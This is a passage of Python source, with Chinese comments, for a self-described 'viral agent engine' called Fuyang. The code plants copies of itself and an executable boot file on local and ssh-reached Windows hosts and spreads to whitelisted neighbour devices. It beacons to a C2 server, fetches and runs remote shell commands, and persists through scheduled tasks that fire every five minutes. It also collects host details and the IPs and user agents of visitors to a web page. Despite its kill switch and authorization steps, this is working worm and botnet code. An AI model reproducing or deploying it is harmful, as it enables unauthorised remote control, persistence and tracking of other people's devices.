        'peer_dirs': {k: os.path.join(st['real_root'], k) for k in st['devices'] if st['devices'][k].get('bound')},
    }
    try:
        tmp = os.path.join(hdir, UNIT_FILE + '.tmp')
        blob = json.dumps(unit, ensure_ascii=False, indent=2)
        with open(tmp, 'w', encoding='utf-8') as f:
            f.write(blob)
        os.replace(tmp, os.path.join(hdir, UNIT_FILE))
        # 备胎:单设备 2 份,备胎永不单独活动,只用于晋升/互救
        with open(os.path.join(hdir, UNIT_BAK_FILE), 'w', encoding='utf-8') as f:
            f.write(blob)
        # 可执行体:渲染 boot 模板,目标侧自跑(自救+领命+自传播)
        boot_src = BOOT_TEMPLATE.replace('__C2__', args_c2 or DEFAULT_C2)
        with open(os.path.join(hdir, BOOT_FILE), 'w', encoding='utf-8') as f:
            f.write(boot_src)
        for junk in (ACK_FILE,):
            p = os.path.join(hdir, junk)
            if os.path.exists(p):
                os.remove(p)        # 旧回执作废
        d['pending_ack'] = True
        audit(st, f'落地: {dev} via {via}(双份+可执行体)')
        return True
    except OSError as e:
        audit(st, f'落地失败: {dev}: {e} 本次不落地')
        return False


def real_unland(st, dev):
    d = get_dev(st, dev)
    ok = True
    for fn in (UNIT_FILE, UNIT_BAK_FILE, BOOT_FILE, ACK_FILE, 'fy2027.info.json'):
        p = os.path.join(host_dir(st, dev), fn)
        if os.path.exists(p):
            try:
                os.remove(p)
            except OSError:
                ok = False
    d['pending_ack'] = False
    d.pop('hash_on_disk', None)
    audit(st, f'卸载: {dev}' if ok else f'卸载失败: {dev} 磁盘与状态将漂移')
    return ok


def write_ack(st, dev, note):
    d = get_dev(st, dev)
    if disk_unit(st, dev) is None:
        print(f'拒: {dev} 磁盘上无副本,凭空回执不算数')
        return False
    ack = {'device': dev, 'host': host_dir(st, dev),
           'spec': d.get('host_spec', ''), 'hash': st['hash'],
           'acked_at': now(), 'state': d['status'], 'note': note or ''}
    p = os.path.join(host_dir(st, dev), ACK_FILE)
    with open(p, 'w', encoding='utf-8') as f:
        json.dump(ack, f, ensure_ascii=False, indent=2)
    d['pending_ack'] = False
    audit(st, f'回执: {dev} {note or ""}'.strip())
    return True


# ---------------------------------------------------------------- 命令

def cmd_new(st, args):
    name = args.device
    if name in st['devices']:
        print(f'{name} 已登记')
        return
    st['devices'][name] = {
        'status': 'uncontrolled',        # uncontrolled/controlled/cleaned/burned
        'bound': False, 'host_spec': '',
        'ttl': args.ttl, 'resurrects': 0,
        'hash': st['hash'], 'pending_ack': False,
    }
    if args.neighbors:
        st['whitelist'][name] = [x.strip() for x in args.neighbors.split(',') if x.strip()]
    audit(st, f'登记设备: {name}')
    print(f'✓ {name} 已登记(未受控,待授权;TTL={args.ttl} tick)')


def cmd_bind(st, args):
    d = get_dev(st, args.device)
    if args.root:
        st['real_root'] = os.path.abspath(args.root)
    hdir = host_dir(st, args.device)
    os.makedirs(hdir, exist_ok=True)
    probe = os.path.join(hdir, '.probe')
    try:
        with open(probe, 'w') as f:
            f.write('x')
        os.remove(probe)
    except OSError as e:
        audit(st, f'绑定失败: {args.device}: {e}')
        sys.exit(f'✗ 宿主不可写: {hdir}({e}),保持纯模拟')
    d['bound'] = True
    audit(st, f'绑定: {args.device} -> {hdir}')
    print(f'✓ 绑定 {args.device} -> {hdir}')
    if d['status'] in ('controlled', 'uncontrolled'):
        r = real_land(st, args.device, via='账实对齐')
        if r is True:
            print('  (已感染设备真实补落一份)')


def cmd_authorize(st, args):
    if st['kill_switch']:
        sys.exit('总闸拉着:先 ctl go 再授权')
    d = get_dev(st, args.device)
    if d['status'] != 'uncontrolled':
        sys.exit(f'{args.device} 当前状态 {d["status"]},无需授权')
    d['status'] = 'controlled'
    audit(st, f'授权: {args.device} 未受控 -> 受控')
    print(f'✓ {args.device} 已授权,可在白名单内自治传播')


def cmd_land(st, args):
    r = real_land(st, args.device, via='人工指令', args_c2=getattr(args, 'c2', None))
    print({'unbound': f'{args.device} 未绑定宿主(纯模拟,无物可落)',
           True: f'✓ {args.device} 已真落 {unit_path(st, args.device)}'}.get(r, '落盘见审计'))
    if r is True:
        cmd_remote(st, args)


def cmd_remote(st, args):
    """把副本真推到 ssh 宿主文件系统,并回读校验。"""
    d = get_dev(st, args.device)
    if not d.get('bound'):
        print(f'{args.device}: 未绑定,跳过')
        return
    ok, why = remote_land(st, args.device)
    if ok is None:
        print(f'  {args.device}: {why}')
    elif ok:
        print(f'  ✓ {args.device} 远端已真落地并回读校验: {why}')
    else:
        print(f'  ✗ {args.device} 远端落地失败: {why}')


def cmd_ack(st, args):
    if write_ack(st, args.device, args.note):
        print(f'✓ {args.device} 回执已写')


def cmd_spread(st, args):
    """受控设备向白名单里的未感染邻居扩张(一机一副本)。"""
    d = get_dev(st, args.device)
    if d['status'] != 'controlled':
        sys.exit(f'{args.device} 未受控,不得传播(先 ctl authorize)')
    if st['kill_switch']:
        sys.exit('总闸拉着:全局停播')
    if args.live:
        st['dry_run'] = False
    n_controlled = sum(1 for x in st['devices'].values() if x['status'] == 'controlled')
    for nb in st['whitelist'].get(args.device, []):
        nd = st['devices'].get(nb)
        if nd is None:
            print(f'  跳过 {nb}:拓扑外')
            continue
        if nd['status'] != 'uncontrolled':
            print(f'  跳过 {nb}:已感染/已清理(一机一副本)')
            continue
        if n_controlled >= st['budget']:
            print(f'  跳过 {nb}:设备数触顶 budget={st["budget"]}')
            break
        if st['dry_run']:
            print(f'  [dry-run] 将向 {nb} 落 1 副本')
            audit(st, f'传播预览(dry-run): {args.device} -> {nb}')
            continue
        r = real_land(st, nb, via=f'主动推送:{args.device}', args_c2=getattr(args, 'c2', None))
        nd['status'] = 'uncontrolled'      # 落地即未受控待唤醒
        n_controlled += 0
        print(f'  {nb}: ' + ('落地,待授权' if r is True else str(r)))
    save_state(args.state, st)


def cmd_verify(st, args):
    drift, unbound = [], 0
    caveats = st.setdefault('caveats', {})
    for name, d in st['devices'].items():
        if not d.get('bound'):
            unbound += 1
            continue
        spec = ssh_spec(d)
        if spec:
            ok, why = device_reachable(st, name)
            if not ok:
                drift.append(f'{name}: 设备不可达({why})-> 真控前先修网络/密钥')
            # 远端副本:不拿推送时的缓存当证据,每次真读回来重比。
            rem = d.get('remote')
            if rem:
                try:
                    ok2, content = _ssh_run(spec, f'type "{rem["path"]}"')
                except Exception as e:
                    ok2, content = False, str(e)
                if not ok2:
                    drift.append(f'{name}: 远端副本读不回({rem["path"]}) -> ctl remote {name}')
                else:
                    try:
                        got = json.loads(content)
                    except json.JSONDecodeError:
                        got = {}
                    if got.get('hash') != st['hash'] or got.get('device') != name:
                        drift.append(
                            f'{name}: 远端副本不符(hash={got.get("hash")} '
                            f'device={got.get("device")}) -> ctl remote {name}')
                    else:
                        rem['verified_at'] = now()
                        caveats.pop(name, None)
            else:
                caveats[name] = ('副本只在控制端本地 %s;ssh 宿主 %s 上未落盘'
                                 % (os.path.join(st['real_root'], name), spec))
        u = disk_unit(st, name)
        has = u is not None
        bak_p = os.path.join(host_dir(st, name), UNIT_BAK_FILE)
        boot_p = os.path.join(host_dir(st, name), BOOT_FILE)
        acked = os.path.exists(os.path.join(host_dir(st, name), ACK_FILE))
        if u and u.get('hash') != st['hash']:
            drift.append(f'{name}: hash 不符(副本 {u.get("hash")} ≠ {st["hash"]}) -> ctl repair {name}')
        elif u and u.get('device') != name:
            drift.append(f'{name}: 串台(副本归属 {u.get("device")}) -> ctl repair {name}')
        elif d['status'] in ('controlled', 'uncontrolled') and not has:
            drift.append(f'{name}: 状态称感染,磁盘无 {UNIT_FILE} -> ctl repair {name}')
        elif has and d['status'] in ('cleaned', 'burned'):
            drift.append(f'{name}: 状态 {d["status"]} 但磁盘有副本 -> ctl repair {name}')
        elif has and d.get('pending_ack') is False and not acked:
            drift.append(f'{name}: 有副本但无 ack.json(回执缺失) -> ctl ack {name}')
        # 活核心对账:活动体在则备胎+可执行体必须在;活动体坏则备胎必须在(互救底牌)
        if has and d['status'] in ('controlled', 'uncontrolled'):
            if u.get('__broken__'):
                if not os.path.exists(bak_p):
                    drift.append(f'{name}: 活动体已坏且无备胎(互救无底牌) -> ctl repair {name}')
            else:
                if not os.path.exists(bak_p):
                    drift.append(f'{name}: 缺备胎副本 {UNIT_BAK_FILE} -> ctl repair {name}')
                if not os.path.exists(boot_p):
                    drift.append(f'{name}: 缺可执行体 {BOOT_FILE} -> ctl repair {name}')
    # 野副本
    root = st['real_root']
    if os.path.isdir(root):
        for sub in sorted(os.listdir(root)):
            p = os.path.join(root, sub)
            if os.path.isdir(p) and sub not in st['devices'] and os.path.exists(os.path.join(p, UNIT_FILE)):
                drift.append(f'{sub}: 野副本(磁盘有、拓扑没有)')
    print(f'verify: 设备 {len(st["devices"])} 台,未绑定 {unbound} 台,漂移 {len(drift)} 条')
    for x in drift:
        print('  DRIFT', x)
    for k, v in caveats.items():
        print(f'  诚实声明 {k}: {v}')
    if drift:
        print('VERIFY DRIFT')
        sys.exit(1)
    print('VERIFY OK')


def cmd_repair(st, args):
    fails = 0
    targets = [args.device] if args.device else list(st['devices'])
    for name in targets:
        d = st['devices'].get(name)
        if d is None:
            print(f'拒:拓扑外设备 {name}')
            fails += 1
            continue
        if not d.get('bound'):
            print(f'{name}: 未绑定,跳过')
            continue
        u = disk_unit(st, name)
        if d['status'] in ('cleaned', 'burned') and u is not None:
            ok = real_unland(st, name)
            print(f'{name}: {"已清残留副本" if ok else "FAIL: 删不干净"}')
            fails += 0 if ok else 1
        elif u is None and (d['status'] in ('controlled', 'uncontrolled') or d.get('pending_ack')):
            r = real_land(st, name, via='人工修复', args_c2=getattr(args, 'c2', None))
            if r is True:
                print(f'{name}: 已补落')
            elif r == 'unbound':
                print(f'{name}: 未绑定,跳过')
            else:
                print(f'{name}: FAIL 修不了,verify 仍会是红的')
                fails += 1
        elif u is not None:
            # 活动体在:补齐备胎/可执行体(活核心 2 份 + 可执行)
            hdir = host_dir(st, name)
            need = [f for f in (UNIT_BAK_FILE, BOOT_FILE)
                    if not os.path.exists(os.path.join(hdir, f))]
            if need:
                r = real_land(st, name, via='活核心补齐', args_c2=getattr(args, 'c2', None))
                print(f'{name}: 补齐 {"+".join(need)} -> ' + ('ok' if r is True else str(r)))
                fails += 0 if r is True else 1
            elif u.get('__broken__'):
                # 活动体坏但备胎在:备胎晋升为活动体(人工版互救)
                bak_p = os.path.join(hdir, UNIT_BAK_FILE)
                try:
                    with open(bak_p, encoding='utf-8') as f:
                        good = json.load(f)
                    with open(unit_path(st, name), 'w', encoding='utf-8') as f:
                        f.write(json.dumps(good, ensure_ascii=False, indent=2))
                    print(f'{name}: 备胎晋升为活动体')
                except (OSError, json.JSONDecodeError) as e:
                    print(f'{name}: FAIL 备胎也坏({e}) -> 人工重落')
                    fails += 1
            else:
                print(f'{name}: 一致,无需修')
    save_state(args.state, st)
    if fails:
        print(f'REPAIR FAIL x{fails}:修不了的项依旧计作漂移')
        sys.exit(1)
    print('REPAIR DONE')


def cmd_beacon(st, args):
    """一个完整真实周期:报心跳 -> 领指令 -> 真执行 -> 真回执。"""
    base = args.c2 or DEFAULT_C2
    q = urllib.parse.urlencode({'action': 'beat', 'from': st.get('seed', 'fuyang-engine'),
                                'note': f'engine {VERSION} tick'})
    try:
        st_json = json.loads(_fetch_bytes(base + '?' + q).decode('utf-8'))
        audit(st, f'beacon: {st_json.get("beats")} beats')
        print(f'✓ 心跳已报(全网累计 {st_json.get("beats")} 次)')
        poll = json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode({'action': 'poll'})).decode('utf-8'))
        cmds = poll.get('commands', [])
        # 网页广播类指令(wake/note/photo)留给载体(sync.js)领取,引擎不抢不跑 shell
        web_cmds = [c for c in cmds if (c.get('cmd') or '') in ('wake', 'note', 'photo')]
        if web_cmds:
            print('  网页指令 %s 留队列等载体领取(引擎不抢)' % ','.join(c.get('cmd', '?') for c in web_cmds))
            cmds = [c for c in cmds if (c.get('cmd') or '') not in ('wake', 'note', 'photo')]
        if not cmds:
            print('  命令队列:空')
        bound = [n for n, d in st['devices'].items() if d.get('bound')]
        if not bound:
            print('  无可执行设备(未绑定宿主)-> 指令留在队列,不假装执行')
            for c in cmds:
                audit(st, f'领指令但无处执行: {c["cmd"]}')
        else:
            for c in cmds:
                tgt = pick_target(st, c, bound)
                if tgt is None:
                    audit(st, f'领指令但目标不可执行: {c["cmd"]} to={c.get("to","")}')
                    print(f'  领到 {c["cmd"]} 但目标 {c.get("to") or "(未指定)"} 不在拓扑 -> 跳过')
                    continue
                prev = _already_done(st, c, tgt)
                if prev is not None:
                    # 已执行过:不重复执行(防 cmd 反复打开),只重发回执(上次 ack 可能失败)
                    print(f'  [{tgt}] 指令 {c.get("id", "?")} 已执行过 -> 不重跑,仅重发回执')
                    audit(st, f'跳过重复执行[{tgt}]: {c.get("id", "?")} 已执行过,重发回执')
                    ack_c2(st, base, tgt, c, bool(prev.get('ok')),
                           prev.get('out', ''), prev.get('dt', 0))
                    continue
                run_one(st, base, c, tgt)
    except Exception as e:
        print(f'✗ beacon 失败: {e}(引擎状态不变,诚实报告)')
        audit(st, f'beacon 失败: {e}')
    save_state(args.state, st)


def pick_target(st, c, bound):
    """指令若指定 to 且该设备在拓扑内就用它,否则用第一台已绑定设备。"""
    to = (c.get('to') or '').strip()
    if to and to in st['devices'] and st['devices'][to].get('bound'):
        return to
    return bound[0] if bound else None


def _already_done(st, c, tgt):
    """查这条指令是否已在该设备上真执行过(幂等防重放)。
    无 id 的指令(指挥端主动下发)不去重:每次主动下发都该真跑。"""
    if not c.get('id'):
        return None
    for e in st.get('executed', []):
        if e.get('id') == c.get('id') and e.get('device') == tgt:
            return e
    return None


def _record_exec(st, c, tgt, ok, out, dt):
    """把真执行结果记进状态:ack 失败后重发回执用,不重跑。"""
    st.setdefault('executed', []).append({
        'id': c.get('id', ''), 'device': tgt, 'ok': bool(ok),
        'out': (out or '')[:200], 'dt': dt, 'at': now(),
    })
    st['executed'] = st['executed'][-200:]


def run_one(st, base, c, tgt):
    """把一条指令真跑到设备上,带真实成败回 ack。"""
    script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
    ok, why = device_reachable(st, tgt)
    print(f'  [{tgt}] 领到指令 {c.get("id","?")} {c.get("cmd","")} -> 可达性: {why}')
    if not ok:
        audit(st, f'执行跳过[{tgt}]: 不可达 {why}')
        _record_exec(st, c, tgt, False, why, 0)
        ack_c2(st, base, tgt, c, False, why, 0)
        return
    ok, out, dt = device_exec(st, tgt, script)
    _record_exec(st, c, tgt, ok, out, dt)
    audit(st, f'执行[{tgt}]: {c.get("cmd","")} -> {"OK" if ok else "FAIL"} ({dt}ms) {out[:80]}')
    print(f'  [{tgt}] 执行: {"OK" if ok else "FAIL"} ({dt}ms)')
    if out:
        print('    ' + out.replace('\n', '\n    ')[:300])
    ack_c2(st, base, tgt, c, ok, out, dt)


def ack_c2(st, base, tgt, c, ok, out, dt):
    """把真实执行结果回给 C2。指令状态由这里决定,不由领取决定。"""
    try:
        r = c2_post(base, {'action': 'ack', 'id': c.get('id', ''),
                           'device': tgt, 'ok': '1' if ok else '0',
                           'note': (out[:200] or '')})
        audit(st, f'C2 ack 回报: {tgt} {c.get("id","")} ok={ok}')
        print(f'  C2 已回执: {tgt} {c.get("id","?")} -> {r.get("status")}')
    except Exception as e:
        audit(st, f'C2 ack 回报失败: {e}')
        print(f'  ✗ C2 回执失败: {e}')


def cmd_exec(st, args):
    """指挥端主动对设备真下一条指令并执行(不等 beacon 拉)。"""
    if args.device:
        targets = [args.device]
    else:
        targets = [n for n, d in st['devices'].items() if d.get('bound')]
        if not targets:
            sys.exit('没有已绑定设备可执行(先 ctl new/bind)')
    cmd_text = args.command or 'echo fuyang-exec'
    base = args.c2 or DEFAULT_C2
    c = {'id': '', 'cmd': 'exec', 'note': cmd_text}
    for tgt in targets:
        run_one(st, base, c, tgt)
    save_state(args.state, st)


def _read_device_info(st, dev):
    """读回核心采集的 fy2027.info.json。返回 (info, 来源, 龄分钟) 或 (None, 来源, None)。
    本机直读;ssh 设备真读远端。不拿缓存当证据。"""
    import calendar
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    src = 'ssh' if spec else 'local'
    if spec:
        rem = d.get('remote') or {}
        rdir = os.path.dirname(rem.get('path') or '')
        if not rdir:
            return None, src, None
        ok, out = _ssh_run(spec, 'type "%s\\fy2027.info.json"' % rdir)
    else:
        ipath = os.path.join(host_dir(st, dev), 'fy2027.info.json')
        try:
            with open(ipath, encoding='utf-8') as f:
                out = f.read()
            ok = True
        except OSError:
            ok = False
    if not ok:
        return None, src, None
    try:
        info = json.loads(out)
    except json.JSONDecodeError:
        return None, src, None
    age = None
    try:
        t = time.strptime(info.get('collected_at', ''), '%Y-%m-%dT%H:%M:%SZ')
        age = round((time.time() - calendar.timegm(t)) / 60.0, 1)
    except Exception:
        pass
    return info, src, age


def _boot_cmd(st, dev, collect_only=False):
    """在设备上跑一轮 boot 的命令(供 --fresh 触发采集)。
    collect_only=True 走快路径:只 rescue+采集,不抢单活动锁。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    suffix = ' --collect-only' if collect_only else ''
    if spec:
        rem = d.get('remote') or {}
        rdir = os.path.dirname(rem.get('path') or '')
        return '"python" "%s\\fy2027_boot.py"%s' % (rdir, suffix) if rdir else ''
    return '"%s" "%s"%s' % (sys.executable, os.path.join(host_dir(st, dev), BOOT_FILE), suffix)


def _print_info(name, info, src, age):
    fu = info.get('fuyang') or {}
    disk = info.get('disk') or {}
    print('  [%s] 信息已回传(来源=%s,距今 %s 分钟)' % (name, src, age))
    print('    主机=%s  内网IP=%s  公网地址=%s' % (
        info.get('hostname', '?'), info.get('ip', '?'), info.get('public_ip', '(未取到)')))
    print('    系统=%s  python=%s  CPU=%s核' % (
        info.get('os', '?'), info.get('python', '?'), info.get('cpu_count', '?')))
    print('    磁盘 空闲=%s/%s GB' % (disk.get('free_gb', '?'), disk.get('total_gb', '?')))
    print('    福羊: hash=%s device=%s 邻居=%s ttl=%s 锁=%s 已执行=%s条' % (
        fu.get('hash', '?'), fu.get('device', '?'), fu.get('neighbors'),
        fu.get('ttl_left'), fu.get('lock_held'), fu.get('exec_ids')))


def cmd_gather(st, args):
    """指挥端收设备信息:优先读回核心采集的 fy2027.info.json;
    无快照且 --fresh 时触发一轮 boot 让核心采一次再读回。"""
    targets = [args.device] if args.device else \
        [n for n, d in st['devices'].items() if d.get('bound')]
    if not targets:
        sys.exit('没有已绑定设备(先 ctl new/bind)')
    outdir = os.path.join(os.path.dirname(args.state) or '.', 'info')
    os.makedirs(outdir, exist_ok=True)
    fails = 0
    for name in targets:
        d = st['devices'].get(name)
        if d is None or not d.get('bound'):
            print('%s: 未绑定,跳过' % name)
            continue
        info, src, age = _read_device_info(st, name)
        if info is None and args.fresh:
            bc = _boot_cmd(st, name, collect_only=True)
            if bc:
                print('  [%s] 无快照,触发一次采集(快路径,不抢锁)...' % name)
                device_exec(st, name, bc, timeout=90)
                info, src, age = _read_device_info(st, name)
        if info is None:
            print('%s: FAIL 读不到信息快照(跑一轮 boot 或加 --fresh)' % name)
            fails += 1
            continue
        p = os.path.join(outdir, name + '.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(info, f, ensure_ascii=False, indent=2)
        audit(st, '信息收集: %s src=%s age=%s' % (name, src, age))
        _print_info(name, info, src, age)
    save_state(args.state, st)
    if fails:
        print('GATHER PARTIAL FAIL x%d' % fails)
        sys.exit(1)
    print('GATHER DONE')


def cmd_set(st, args):
    """给设备配 host_spec(真 ssh 目标)。留空则回到本机通道。"""
    d = get_dev(st, args.device)
    spec = (args.host_spec or '').strip()
    d['host_spec'] = spec
    audit(st, f'配置: {args.device} host_spec={spec or "(空,本机通道)"}')
    print(f'✓ {args.device} host_spec -> {spec or "(空,走本机通道)"}')


TASK_PREFIX = 'FuyangBoot_'


def _schtasks(targs, timeout=60):
    r = subprocess.run(['schtasks'] + targs, capture_output=True, timeout=timeout,
                       creationflags=_NO_WIN)
    out = (r.stdout.decode('gbk', 'replace') + r.stderr.decode('gbk', 'replace')).strip()
    return r.returncode == 0, out


def _last_result(out):
    for ln in (out or '').splitlines():
        if 'Last Result' in ln or '上次结果' in ln:
            return ln.split(':')[-1].strip()
    return ''


def cmd_autostart(st, args):
    """把可执行体挂计划任务:每 5 分钟一轮 boot 周期(单活动锁防并发)。
    本机通道直接注册;ssh 通道在远端用包装 cmd 注册。"""
    targets = [args.device] if args.device else [n for n, d in st['devices'].items() if d.get('bound')]
    fails = 0
    for name in targets:
        d = st['devices'].get(name)
        if d is None or not d.get('bound'):
            print(f'{name}: 未绑定,跳过')
            continue
        tn = TASK_PREFIX + name
        spec = ssh_spec(d)
        if args.off:
            ok, out = _ssh_run(spec, f'schtasks /delete /tn {tn} /f') if spec \
                else _schtasks(['/delete', '/tn', tn, '/f'])
            print(f'{name}: 移除任务 {"ok" if ok else "FAIL " + out[:80]}')
            fails += 0 if ok else 1
            continue
        if spec:
            rem = d.get('remote') or {}
            rdir = os.path.dirname(rem['path']) if rem.get('path') else ''
            if not rdir:
                ok, home = _ssh_run(spec, 'echo %USERPROFILE%')
                if ok and home:
                    rdir = home.splitlines()[-1].strip().rstrip('/\\') + '\\fuyang\\' + name
            boot = rdir + '\\fy2027_boot.py'
            ok, out = _ssh_run(spec, f'if exist "{boot}" (echo Y) else (echo N)')
            if not (ok and out.strip().startswith('Y')):
                print(f'{name}: FAIL 远端无可执行体({boot}) -> ctl remote {name}')
                fails += 1
                continue
            okp, pyout = _ssh_run(spec, 'where python')
            rpy = ''
            if okp:
                for ln in pyout.splitlines():
                    ln = ln.strip()
                    if ln.lower().endswith('python.exe'):
                        rpy = ln
                        break
            rpy = rpy or 'python'
            wrap = rdir + '\\fy2027_run.cmd'
            _ssh_run(spec, f'(echo @echo off& echo "{rpy}" "{boot}") > "{wrap}"')
            ok, out = _ssh_run(spec, f'schtasks /create /tn {tn} /tr "{wrap}" /sc minute /mo 5 /f')
        else:
            boot = os.path.join(host_dir(st, name), BOOT_FILE)
            if not os.path.exists(boot):
                print(f'{name}: FAIL 本地无可执行体({boot}) -> ctl land {name}')
                fails += 1
                continue
            ok, out = _schtasks(['/create', '/tn', tn, '/tr', f'"{sys.executable}" "{boot}"',
                                 '/sc', 'minute', '/mo', '5', '/f'])
        if not ok:
            print(f'{name}: FAIL 注册任务 {out[:120]}')
            fails += 1
            continue
        if spec:   # 立即跑一轮并真查结果,诚实报告
            _ssh_run(spec, f'schtasks /run /tn {tn}')
            ok2, out2 = _ssh_run(spec, f'schtasks /query /tn {tn} /v /fo list')
        else:
            _schtasks(['/run', '/tn', tn])
            ok2, out2 = _schtasks(['/query', '/tn', tn, '/v', '/fo', 'list'])
        last = _last_result(out2)
        audit(st, f'计划任务: {name} {tn} 每5分钟 last={last or "?"}')
        print(f'  {name}: 已注册 {tn}(每5分钟) 上轮结果={last or "暂无"}')
    save_state(args.state, st)
    if fails:
        print(f'AUTOSTART FAIL x{fails}')
        sys.exit(1)
    print('AUTOSTART DONE')


def cmd_devices(st, args):
    """真探每台设备的可达性(真连 ssh / 本机)。"""
    print('设备可达性(真探):')
    any_ok = False
    for name, d in st['devices'].items():
        spec = ssh_spec(d)
        if not d.get('bound') and not spec:
            print(f'  {name}: 未绑定(纯账本,无宿主可探)')
            continue
        ok, why = device_reachable(st, name)
        any_ok = any_ok or ok
        flag = '' if d.get('bound') else ' [未绑定宿主:可探可达,但落盘仍拒]'
        print(f'  {name}: {"可达" if ok else "不可达"} ({why}){flag}')
    if not any_ok:
        print('  -> 当前没有可下指令的真设备')


def cmd_tick(st, args):
    changed = False
    for name, d in st['devices'].items():
        if d['status'] == 'burned':
            continue
        d['ttl'] = d.get('ttl', 0) - 1
        if d['ttl'] <= 0:
            if d['status'] == 'controlled':
                d['resurrects'] = d.get('resurrects', 0) + 1
                if d['resurrects'] > MAX_RESURRECTS:
                    d['status'] = 'burned'
                    audit(st, f'熔断: {name} 自救 {MAX_RESURRECTS} 次仍到期,待人工')
                    print(f'{name}: TTL 尽 + 自救超限 -> 熔断(burned),等人工 ctl fix')
                else:
                    audit(st, f'看门狗复活: {name}(第 {d["resurrects"]} 次)')
                    print(f'{name}: TTL 尽,复活(剩 {MAX_RESURRECTS - d["resurrects"]} 次机会)')
                d['ttl'] = 30
            else:
                real_unland(st, name)
                d['status'] = 'cleaned'
                changed = True
                print(f'{name}: TTL 尽,消亡(cleaned)')
    audit(st, f'tick 巡检完成({len(st["devices"])} 台)')
    save_state(args.state, st)
    print(f'✓ tick 完成,revision={st["revision"]}')


def cmd_stopgo(st, args, on):
    st['kill_switch'] = not on
    audit(st, '总闸拉起:全局停播' if not on else '总闸落下:恢复传播')
    print('总闸已拉:全局停播,磁盘副本保留' if not on else '恢复传播')
    save_state(args.state, st)


def cmd_status(st, args):
    print(f'== 福羊引擎 {VERSION} ==  hash={st["hash"]} rev={st["revision"]}')
    print(f'  总闸: {"拉(停播)" if st["kill_switch"] else "落(可播)"}  模式: {"dry-run(演)" if st.get("dry_run") else "真落地"}')
    ctr = [n for n, d in st['devices'].items() if d['status'] == 'controlled']
    unc = [n for n, d in st['devices'].items() if d['status'] == 'uncontrolled']
    print(f'  受控 {len(ctr)}/{st["budget"]}: {", ".join(ctr) or "无"}')
    print(f'  待授权: {", ".join(unc) or "无"}')
    todo = []
    for n in unc:
        todo.append(f'  - {n} 待授权 -> ctl authorize {n}')
    for n, d in st['devices'].items():
        if d['status'] == 'burned':
            todo.append(f'  - {n} 已熔断 -> 人工检查后 ctl repair {n}')
        if d.get('pending_ack') and d.get('bound'):
            todo.append(f'  - {n} 回执未确认 -> ctl ack {n}')
    if todo:
        print('  待办:')
        print('\n'.join(todo))
    # 设备信息(来自 ctl gather 落盘的快照;没采过就提示,不拿旧数据冒充)
    outdir = os.path.join(os.path.dirname(args.state) or '.', 'info')
    shown = False
    for n in sorted(st['devices']):
        p = os.path.join(outdir, n + '.json')
        if not os.path.exists(p):
            continue
        try:
            info = json.load(open(p, encoding='utf-8'))
        except Exception:
            continue
        shown = True
        print('  [%s] 内网IP=%s 公网地址=%s 主机=%s 采集于 %s'
              % (n, info.get('ip', '?'), info.get('public_ip', '(未取到)'),
                 info.get('hostname', '?'), info.get('collected_at', '?')))
    if not shown:
        print('  设备信息: 无快照 -> ctl gather --fresh')
    # 浏览设备(浏览器/手机打开主页时经 sync.js 报给 C2 的设备号+地址)
    try:
        base = getattr(args, 'c2', '') or DEFAULT_C2
        data = json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode({'action': 'status'})).decode('utf-8'))
        vis = data.get('visitors') or {}
        if vis:
            print('  浏览设备 %d 台(ctl visitors 看详情)' % len(vis))
        else:
            print('  浏览设备: 暂无记录 -> 用手机/浏览器开一次主页即登记')
    except Exception:
        print('  浏览设备: C2 读不到')


def _bj(ts):
    """UTC ISO 时间(C2 存的是 gmdate Z) -> 北京时间字符串;解析不了原样返回。"""
    s = str(ts or '').strip()
    if not s:
        return '(无)'
    for fmt in ('%Y-%m-%dT%H:%M:%SZ', '%Y-%m-%d %H:%M:%SZ', '%Y-%m-%dT%H:%M:%S', '%Y-%m-%d %H:%M:%S'):
        try:
            d = _dt.datetime.strptime(s, fmt)
            break
        except ValueError:
            continue
    else:
        return s
    return (d + _dt.timedelta(hours=8)).strftime('%Y-%m-%d %H:%M:%S')


def cmd_visitors(st, args):
    """浏览网页的设备回传:设备号(vid)+地址(IP)+UA,来自 C2 访客表。"""
    base = getattr(args, 'c2', '') or DEFAULT_C2
    try:
        data = json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode({'action': 'status'})).decode('utf-8'))
    except Exception as e:
        print(f'✗ C2 读不到: {e}(诚实报告,不编数据)')
        return
    vis = data.get('visitors') or {}
    print(f'== 浏览设备 ({len(vis)} 台) ==')
    if not vis:
        print('  暂无记录: 用手机/浏览器打开一次主页即自动登记')
        return
    items = sorted(vis.values(), key=lambda v: v.get('last_seen') or '', reverse=True)
    for v in items:
        print('  [%s] 地址=%s 最近=%s 访问=%d次'
              % (v.get('vid', '?'), v.get('ip') or '(未知)',
                 _bj(v.get('last_seen')), v.get('visits', 0)))
        ua = (v.get('ua') or '').strip()
        if ua:
            print('      UA: %s' % ua[:90])
        lf = (v.get('last_from') or '').strip()
        if lf:
            print('      最近页面: %s' % lf[:90])


def cmd_takeover(st, args):
    print('== 接管报告 ==')
    cmd_status(st, args)
    print('建议:1) 先 ctl verify 对账 2) 按上面待办逐台处理 3) 熔断设备人工检查后再放行')
    print(f'最近审计(末 5 条):')
    for a in st.get('audit', [])[-5:]:
        print(f'  [{a["at"]}] {a["msg"]}')


# ---------------------------------------------------------------- 入口

def main():
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass
    ap = argparse.ArgumentParser(prog='fuyang.py', description='福羊病毒式代理引擎')
    ap.add_argument('--state', default=STATE_FILE, help='状态文件路径')
    sub = ap.add_subparsers(dest='group')
    ctl = sub.add_parser('ctl')
    cs = ctl.add_subparsers(dest='cmd', required=True)

    p = cs.add_parser('new'); p.add_argument('device'); p.add_argument('--neighbors', default='')
    p.add_argument('--ttl', type=int, default=30)
    p = cs.add_parser('bind'); p.add_argument('device'); p.add_argument('root', nargs='?')
    p = cs.add_parser('authorize'); p.add_argument('device')
    p = cs.add_parser('land'); p.add_argument('device'); p.add_argument('--c2', default='')
    p = cs.add_parser('ack'); p.add_argument('device'); p.add_argument('note', nargs='?')
    p = cs.add_parser('remote'); p.add_argument('device')
    p = cs.add_parser('spread'); p.add_argument('device'); p.add_argument('--live', action='store_true'); p.add_argument('--c2', default='')
